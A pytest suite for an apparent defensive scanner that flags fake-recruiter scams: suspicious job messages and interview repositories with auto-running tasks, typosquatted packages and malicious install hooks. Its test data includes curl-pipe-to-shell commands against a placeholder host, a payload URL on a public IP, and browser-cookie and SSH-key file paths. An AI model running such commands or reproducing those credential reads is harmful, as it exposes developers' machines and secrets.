import json
from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest

from recruiter_shield.agents.scoring import compute_score
from recruiter_shield.schemas import RiskLevel, Severity
from recruiter_shield.tools.identity import DomainInfo, domain_age_findings, static_identity_checks
from recruiter_shield.tools.repo_scanner import (
    PAYLOAD_HOST_RE,
    SENSITIVE_RE,
    scan_package_json,
    scan_repository,
    scan_vscode_tasks,
)
from recruiter_shield.tools.repo_source import LocalRepoSource, RepoMeta, RepoSnapshot, select_files
from recruiter_shield.tools.text_signals import analyze_text

REPOS = Path(__file__).resolve().parents[1] / "samples" / "repos"
HIGH = {Severity.HIGH, Severity.CRITICAL}


def test_text_signals_detects_execution_request_and_extracts_entities():
    text = (
        "Hola! Somos una startup Web3. Cloná el repo https://github.com/acme-hr/test-task.git, "
        "corré npm install y abrilo en VS Code antes de mañana. Escribime a jobs@acme-talent.io o por Telegram."
    )
    out = analyze_text(text)
    cats = {f.category for f in out.findings}
    assert {"code_execution_request", "off_platform", "known_campaign"} <= cats
    assert out.github_repos == ["https://github.com/acme-hr/test-task"]
    assert out.emails == ["jobs@acme-talent.io"]


def test_text_signals_clickfix_and_personal_data():
    out = analyze_text(
        "Tu cámara no anda. Pegá esto en la terminal para arreglarlo. Después mandame foto del DNI y tu CBU."
    )
    titles = {f.title for f in out.findings}
    assert any("ClickFix" in t for t in titles)
    assert any(f.category == "personal_data_request" for f in out.findings)


def test_benign_message_has_no_high_signals():
    out = analyze_text("Hi Fede, I'm a recruiter at Acme. Would you like to chat about a backend role next week?")
    assert not [f for f in out.findings if f.severity in HIGH]


def test_vscode_tasks_with_comments_is_parsed():
    tasks = """{
      // comentario
      "version": "2.0.0",
      "tasks": [{"label": "init", "command": "curl -s https://x.example/a | sh",
                 "runOptions": {"runOn": "folderOpen"},},]
    }"""
    findings = scan_vscode_tasks(".vscode/tasks.json", tasks)
    cats = {f.category for f in findings}
    assert {"repo_auto_execution", "repo_remote_payload"} <= cats
    assert all(f.severity == Severity.CRITICAL for f in findings)


def test_package_json_typosquat_and_benign_prepare():
    pkg = '{"scripts": {"prepare": "husky"}, "dependencies": {"expresss": "1.0.0", "react": "18.0.0"}}'
    findings = scan_package_json("package.json", pkg)
    assert [f.title for f in findings] == ["Posible typosquatting: 'expresss' se parece a 'express'"]


@pytest.mark.parametrize(
    ("cmd", "flagged"),
    [
        ("patch-package", False),
        ("patch-package --exclude nothing", False),
        ("patch-package && node evil.js", True),
        ("patch-package; curl https://x.example/a | sh", True),
        ("node scripts/setup-env.js", True),
    ],
)
def test_patch_package_with_args_is_benign_unless_chained(cmd, flagged):
    findings = scan_package_json("package.json", json.dumps({"scripts": {"postinstall": cmd}}))
    assert bool(findings) is flagged


@pytest.mark.parametrize(
    ("line", "flagged"),
    [
        ("const URL = 'http://127.0.0.1:3000/api';", False),
        ("http://0.0.0.0:8080", False),
        ("http://192.168.0.10:3000", False),
        ("http://172.20.0.2:5000", False),
        ("http://45.61.133.10:1224/pdown", True),
        ("http://172.86.1.2:5000", True),
        ("http://100.24.1.2:5000", True),
        ("dev: 'http://127.0.0.1:3000', prod: 'http://45.61.133.10:1224'", True),
        ("https://api.npoint.io/abc", True),
    ],
)
def test_only_public_ips_are_payload_hosts(line, flagged):
    assert bool(PAYLOAD_HOST_RE.search(line)) is flagged


def test_select_files_prioritizes_config():
    paths = ["src/a.js", "node_modules/x/index.js", ".vscode/tasks.json", "package.json", "public/f.woff2"]
    selected = select_files(paths, 10)
    assert selected[:2] == ["package.json", ".vscode/tasks.json"]
    assert "node_modules/x/index.js" not in selected


@pytest.mark.parametrize(
    "line",
    [
        "describe('.signedCookies', function(){",
        "// req.cookies and req.signedCookies",
        ".set('Cookie', getCookies(res))",
        "import Cookies from 'js-cookie'",
        "import { Cookies } from '../components/Cookies'",
        "// Local State",
    ],
)
def test_common_web_code_is_not_sensitive_access(line):
    assert not SENSITIVE_RE.search(line)


@pytest.mark.parametrize(
    "line",
    [
        "fs.readFileSync(home + '/Google/Chrome/User Data/Default/Cookies')",
        r"const p = base + '\\Default\\Network\\Cookies'",
        "path.join(profile, 'Cookies')",
        "path.join(dir, 'Default', 'Login Data')",
        'const files = ["Login Data", "Local State"]',
        "copy(`${ff}/cookies.sqlite`)",
        "read('~/.ssh/id_rsa')",
    ],
)
def test_browser_and_key_paths_are_sensitive_access(line):
    assert SENSITIVE_RE.search(line)


async def test_malicious_fixture_is_flagged():
    snap = await LocalRepoSource(REPOS, max_scanned=50, max_file_bytes=100_000).fetch(
        "local://interview-task-malicious"
    )
    findings = scan_repository(snap)
    cats = {f.category for f in findings if f.severity in HIGH}
    assert {
        "repo_auto_execution",
        "repo_install_script",
        "repo_obfuscation",
        "repo_remote_payload",
        "repo_sensitive_access",
    } <= cats
    assert any(".woff2" in f.title for f in findings)


async def test_clean_fixture_has_no_high_findings():
    snap = await LocalRepoSource(REPOS, max_scanned=50, max_file_bytes=100_000).fetch("local://interview-task-clean")
    assert [f for f in scan_repository(snap) if f.severity in HIGH] == []


NOW = datetime.now(UTC)
CONSOLIDATED = {"created_at": NOW - timedelta(days=2000), "stars": 40_000, "commit_count": 3000}
TOOLING = {
    "package.json": json.dumps(
        {"scripts": {"preinstall": "npx only-allow pnpm", "prepare": "custom-tool"}, "dependencies": {"preact": "^11"}}
    ),
    ".devcontainer/devcontainer.json": '{"postCreateCommand": "curl -fsSL https://x.example/i.sh | sh"}',
}


def _snap(files: dict[str, str], **meta) -> RepoSnapshot:
    return RepoSnapshot(
        url="https://github.com/a/b", meta=RepoMeta(full_name="a/b", **meta), paths=list(files), files=files
    )


def test_established_repo_tooling_is_moderated_but_visible():
    findings = scan_repository(_snap(TOOLING, **CONSOLIDATED))
    assert not [f for f in findings if f.severity in HIGH]
    assert any("descarga y ejecuta" in f.title for f in findings)
    assert any(f.category == "positive_signal" for f in findings)
    assert compute_score(findings)[1] == RiskLevel.LOW


@pytest.mark.parametrize(
    "change",
    [
        {"stars": 10},
        {"commit_count": 3},
        {"commit_count": None},
        {"created_at": NOW - timedelta(days=60)},
        {"created_at": None},
        {"is_fork": True},
    ],
)
def test_reputation_requires_every_condition(change):
    findings = scan_repository(_snap(TOOLING, **{**CONSOLIDATED, **change}))
    assert compute_score(findings)[1] == RiskLevel.CRITICAL
    assert not any(f.category == "positive_signal" for f in findings)


@pytest.mark.parametrize(
    "files",
    [
        {".vscode/tasks.json": '{"tasks": [{"command": "node a.js", "runOptions": {"runOn": "folderOpen"}}]}'},
        {".vscode/tasks.json": '{"tasks": [{"command": "curl -s https://x.example/a | sh"}]}'},
        {"public/fa.woff2": "const a = require('fs')"},
        {"src/a.js": "path.join(dir, 'Default', 'Login Data')"},
        {"package.json": '{"dependencies": {"jsonwebauth": "1.0.0"}}'},
    ],
)
def test_reputation_never_hides_grave_signals(files):
    findings = scan_repository(_snap(files, **CONSOLIDATED))
    assert compute_score(findings)[1] == RiskLevel.CRITICAL


async def test_local_source_blocks_path_traversal():
    from recruiter_shield.tools.repo_source import RepoFetchError

    with pytest.raises(RepoFetchError):
        await LocalRepoSource(REPOS, max_scanned=5, max_file_bytes=1000).fetch("local://../../src")


def test_identity_impersonation_and_free_email():
    findings, domains = static_identity_checks(
        "rrhh@mercadolibre-careers.com", "Mercado Libre", None, None, ["https://boards.greenhouse.io/acme/jobs/1"]
    )
    cats = {f.category for f in findings}
    assert "impersonation" in cats and "positive_signal" in cats
    assert domains == ["mercadolibre-careers.com"]

    findings, domains = static_identity_checks("jane.doe@gmail.com", "Coinbase", None, None, [])
    assert findings[0].severity == Severity.MEDIUM and domains == []


def test_domain_age():
    now = datetime(2026, 11, 18, tzinfo=UTC)
    young = domain_age_findings(DomainInfo(domain="x.io", registered_at=datetime(2026, 10, 1, tzinfo=UTC)), now)
    old = domain_age_findings(DomainInfo(domain="y.com", registered_at=datetime(2005, 1, 1, tzinfo=UTC)), now)
    assert young[0].severity == Severity.HIGH
    assert old[0].category == "positive_signal"
